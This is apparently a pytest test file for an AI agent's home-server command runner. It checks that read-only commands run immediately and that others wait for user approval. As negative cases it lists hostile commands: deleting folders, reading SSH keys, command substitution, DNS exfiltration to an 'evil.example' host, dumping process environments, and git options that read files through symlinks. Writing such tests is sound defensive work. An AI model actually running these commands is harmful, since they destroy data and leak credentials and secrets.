"""Commands June runs on the home server: basics at once, anything else after your approval."""

import pytest

from helpers import until
from june_server import commands as commands_module
from june_server.commands import Commands
from test_chat import send
from test_local_model import fake_model, model_chat  # noqa: F401 (fixtures)
from test_skills import call


@pytest.mark.parametrize(
    "command",
    ["df -h", "uptime", "uptime && df -h", "ls", "ls -la notes", "cat notes/today.md", "ps aux", "pmset -g", "echo hi"],
)
def test_read_only_basics_run_at_once(tmp_path, command):
    assert Commands(tmp_path).is_safe(command)


@pytest.mark.parametrize(
    "command",
    [
        "rm -rf notes",  # not on the list
        "brew upgrade",
        "cat /etc/hosts",  # outside the workspace
        "cat ~/.ssh/id_ed25519",
        "ls ../../",
        "echo hi; rm notes",  # chaining
        "uptime && rm -rf notes",  # a chain with one unsafe part
        "uptime &&",
        "echo $(whoami)",
        "cat notes > copy",
        "ping example.com",  # a host name is a way out: the name itself carries data in the DNS lookup
        "ping -c 1 2001:db8::9",  # so does an address
        "ping -c 1 secret-value.evil.example",
        "pmset sleepnow",
        "",
        "echo 'unclosed",
    ],
)
def test_anything_else_asks_first(tmp_path, command):
    assert not Commands(tmp_path).is_safe(command)


def test_a_command_runs_in_the_workspace_with_a_time_limit(tmp_path, monkeypatch):
    commands = Commands(tmp_path / "workspace")
    assert commands.run("pwd", shell=True) == (0, str((tmp_path / "workspace").resolve()))
    monkeypatch.setattr(commands_module, "TIMEOUT_SECONDS", 1)
    assert commands.run("sleep 5", shell=True) == (124, "stopped after 1 s")
    code, output = commands.run("yes | head -c 9000", shell=True)
    assert code == 0 and output.startswith("…") and len(output) == commands_module.MOST_OUTPUT + 1


def test_june_runs_a_basic_and_reads_the_output(model_chat, fake_model):
    fake_model.replies += [call("run_command", command="echo plenty of room", why="check"), "plenty of room"]
    events = send(model_chat, text="how's the disk", agent="local")
    assert ("tool", {"summary": "ran echo plenty of room"}) in events
    assert "proposal" not in [name for name, _ in events]
    assert fake_model.calls[-1]["messages"][-1]["content"] == "exit 0\nplenty of room"


def test_anything_else_waits_for_your_approval(model_chat, fake_model):
    workspace = model_chat.app.state.june.commands.workspace
    fake_model.replies += [call("run_command", command="touch made-by-june.txt", why="Make a test file"), "card's up"]
    events = send(model_chat, text="make a file", agent="local")
    proposal = dict(events)["proposal"]
    assert (proposal["kind"], proposal["title"], proposal["status"]) == ("other", "Run a command on the home server", "waiting")
    assert proposal["details"] == [{"id": "command", "label": "Command", "value": "touch made-by-june.txt", "editable": False}]
    assert events[-1][1]["proposals"][0]["id"] == proposal["id"]
    assert not (workspace / "made-by-june.txt").exists()  # nothing yet

    decided = model_chat.post(f"/v1/proposals/{proposal['id']}", json={"decision": "approve", "revision": 1})
    assert decided.json()["status"] == "approved"
    until(lambda: model_chat.get(f"/v1/proposals/{proposal['id']}").json()["status"] == "done")
    assert (workspace / "made-by-june.txt").exists()


def test_a_denied_command_never_runs(model_chat, fake_model):
    workspace = model_chat.app.state.june.commands.workspace
    fake_model.replies += [call("run_command", command="touch nope.txt", why="Make a file"), "ok"]
    proposal = dict(send(model_chat, text="make a file", agent="local"))["proposal"]
    model_chat.post(f"/v1/proposals/{proposal['id']}", json={"decision": "deny", "revision": 1})
    assert model_chat.get(f"/v1/proposals/{proposal['id']}").json()["status"] == "denied"
    assert not (workspace / "nope.txt").exists()


def test_a_command_that_fails_says_so(model_chat, fake_model):
    fake_model.replies += [call("run_command", command="mkdir no-such-folder/inside", why="Make a folder"), "asked"]
    proposal = dict(send(model_chat, text="look", agent="local"))["proposal"]
    model_chat.post(f"/v1/proposals/{proposal['id']}", json={"decision": "approve", "revision": 1})
    until(lambda: model_chat.get(f"/v1/proposals/{proposal['id']}").json()["status"] == "failed")
    assert model_chat.get(f"/v1/proposals/{proposal['id']}").json()["result"].startswith("Exit ")


def test_a_safe_chain_runs_part_by_part(tmp_path):
    commands = Commands(tmp_path)
    assert commands.run("echo one && echo two", shell=False) == (0, "one\ntwo")
    code, output = commands.run("echo one && ls missing-folder && echo never", shell=False)
    assert code != 0 and output.startswith("one") and "never" not in output


# --- a link in the workspace, and read-only commands that were not read-only ---


@pytest.fixture
def linked(tmp_path):
    """A workspace with a link to a file outside it, and a link to a folder outside it."""
    outside = tmp_path / "outside"
    outside.mkdir()
    (outside / "secret.txt").write_text("outside-data")
    workspace = tmp_path / "workspace"
    (workspace / "notes").mkdir(parents=True)
    (workspace / "notes" / "today.md").write_text("inside-data")
    (workspace / "file-link").symlink_to(outside / "secret.txt")
    (workspace / "folder-link").symlink_to(outside)
    (workspace / "inside-link").symlink_to(workspace / "notes" / "today.md")
    return workspace, outside


def test_a_link_that_leaves_the_workspace_is_not_followed(linked):
    from june_server.commands import list_files, read_file, write_file

    workspace, outside = linked
    assert read_file(workspace, "file-link") == "That path leaves the workspace."
    assert read_file(workspace, "folder-link/secret.txt") == "That path leaves the workspace."
    assert write_file(workspace, "file-link", "overwritten") == "That path leaves the workspace."
    assert write_file(workspace, "folder-link/new.txt", "x") == "That path leaves the workspace."
    assert (outside / "secret.txt").read_text() == "outside-data" and not (outside / "new.txt").exists()
    assert list_files(workspace, "folder-link") == "That path leaves the workspace."
    assert read_file(workspace, "inside-link") == "inside-data"  # a link that stays inside is fine


def test_a_safe_command_does_not_read_through_a_link_that_leaves(linked):
    workspace, _ = linked
    commands = Commands(workspace)
    assert commands.run("cat file-link", shell=False) == (2, "that path leaves the workspace")
    assert commands.run("ls folder-link", shell=False) == (2, "that path leaves the workspace")
    assert commands.run("cat folder-link/secret.txt", shell=False)[0] == 2
    assert commands.run("cat inside-link", shell=False) == (0, "inside-data")
    assert commands.folder("folder-link") is None and commands.folder("notes") == workspace / "notes"


@pytest.mark.parametrize(
    "command",
    [
        "git diff --output=copy.txt",  # writes a file anywhere
        "git diff --output=/tmp/copy.txt",
        "git log --output=copy.txt",
        "git diff --no-index file-a file-b",  # reads any two files
        "git log -Oorder.txt",
        "git diff --ext-diff",
        "git commit --allow-empty -F file-link",  # a link can make that file any file at all
        "git commit --allow-empty --file=file-link",
        "git commit -t file-link -m x",
        "git add --pathspec-from-file=file-link",
        "git add --pathspec-fr=file-link",  # git takes the start of a long option for the whole of it
        "git restore --pathspec-from-file=file-link",
        "git commit --allow-empty --fil=file-link",
        "git commit --allow-empty --temp=file-link -m x",
        "git commit --allow-empty -aF file-link",  # and a short one inside a cluster
        "git commit --allow-empty -sFfile-link",
        "git commit --allow-empty -qF file-link",
        "git commit --allow-empty -m",  # a message with nothing after it
        "git commit --allow-empty -e",
        "git commit --allow-empty --reuse-message=HEAD",
        "git checkout -b -- --pathspec-from-file=file-link",  # git can take that -- as the branch name, then read the option
        "git restore -s -- --pathspec-from-file=file-link",
        "git commit -m -- -F file-link",
        "git diff -- --output=a-file-named-like-an-option",  # asks, even though after a real -- it is only a name
        "ps eww -p 1",  # prints every process's environment
        "ps -e",
        "ps -eww",
        "ps aux -E",
    ],
)
def test_read_only_commands_that_write_or_leak_are_not_safe(tmp_path, command):
    assert not Commands(tmp_path).is_safe(command)


@pytest.mark.parametrize(
    "command",
    [
        "ps", "ps aux", "ps -ax", "git status", "git diff", "git log -3", "git diff --stat",
        "git log -F --grep=v1.2 --oneline",  # -F is a fixed-string search here, and a file only for commit
        "git show -F v1.2",
        "git switch -t origin/main",  # -t is --track here
        "git checkout -t origin/main",
        "git branch -t topic origin/main",
        'git commit -m "plain message"',
        'git commit -am "stage and commit"',
        'git commit -qsm "quiet and signed off"',
        'git commit --allow-empty --message="a message"',
        'git commit -m "-F in the words"',  # the message is whatever follows -m
        "git commit --amend --no-edit",
        "git commit -m 'Update notes' -- notes.md",  # a commit of one file
        "git commit -am 'Update notes' -- notes.md other.md",
    ],
)  # fmt: skip
def test_the_plain_forms_stay_safe(tmp_path, command):
    assert Commands(tmp_path).is_safe(command)


def test_git_is_not_blocked_by_a_file_that_shares_a_word_with_it(linked):
    """A link named ``log`` or ``main`` in the workspace must not stop ``git log`` or ``git switch main``."""
    import subprocess

    workspace, outside = linked
    subprocess.run(["git", "init", "-q", "-b", "main", str(workspace)], check=True)
    (workspace / "log").symlink_to(outside)
    (workspace / "main").symlink_to(outside / "secret.txt")
    subprocess.run(["git", "-C", str(workspace), "add", "log", "main"], check=True)
    subprocess.run(["git", "-C", str(workspace), "-c", "user.name=t", "-c", "user.email=t@users.noreply.github.com", "commit", "-qm", "links"], check=True)
    commands = Commands(workspace)
    assert commands.is_safe("git log") and commands.run("git log", shell=False)[0] == 0
    (workspace / "main").unlink()  # the tracked link is edited, and a diff of it is fine too
    code, output = commands.run("git diff -- main", shell=False)
    assert code == 0 and "outside-data" not in output  # the link's own text, never what it points to


def test_dash_names_after_double_dash_are_checked_and_following_options_ask(linked):
    workspace, outside = linked
    (workspace / "-link").symlink_to(outside / "secret.txt")
    commands = Commands(workspace)
    assert commands.run("cat -- -link", shell=False) == (2, "that path leaves the workspace")
    assert commands.run("cat -- notes/today.md", shell=False) == (0, "inside-data")
    for command in ("ls -R -L", "ls -LR", "ls -H", "du -L", "du -sH", "ls --dereference", "wc --files0-from=names.txt"):
        assert not commands.is_safe(command), command
    for command in ("ls -la", "ls -R", "ls -lah", "du -sh", "du -h notes"):
        assert commands.is_safe(command), command
    listing = commands.run("ls -R", shell=False)[1]
    assert "folder-link" in listing and "secret.txt" not in listing  # a link to a folder is listed, not walked into


def test_commit_with_a_message_file_does_not_read_through_a_link(linked):
    import subprocess

    workspace, outside = linked
    subprocess.run(["git", "init", "-q", str(workspace)], check=True)
    commands = Commands(workspace)
    assert not commands.is_safe("git commit --allow-empty -F file-link")
    assert commands.is_safe('git commit --allow-empty -m "plain message"')  # an ordinary commit stays fine


def test_ping_asks_first_and_is_fenced_once_approved(tmp_path):
    commands = Commands(tmp_path / "workspace")
    assert not commands.is_safe("ping -c 1 secret-value.evil.example")
    assert not commands.is_safe("ping -c 1 secret-value.evil.example && uptime")
    assert commands.sandboxed("ping -c 1 example.com", shell=True)  # approved: runs in the sandbox, with no network
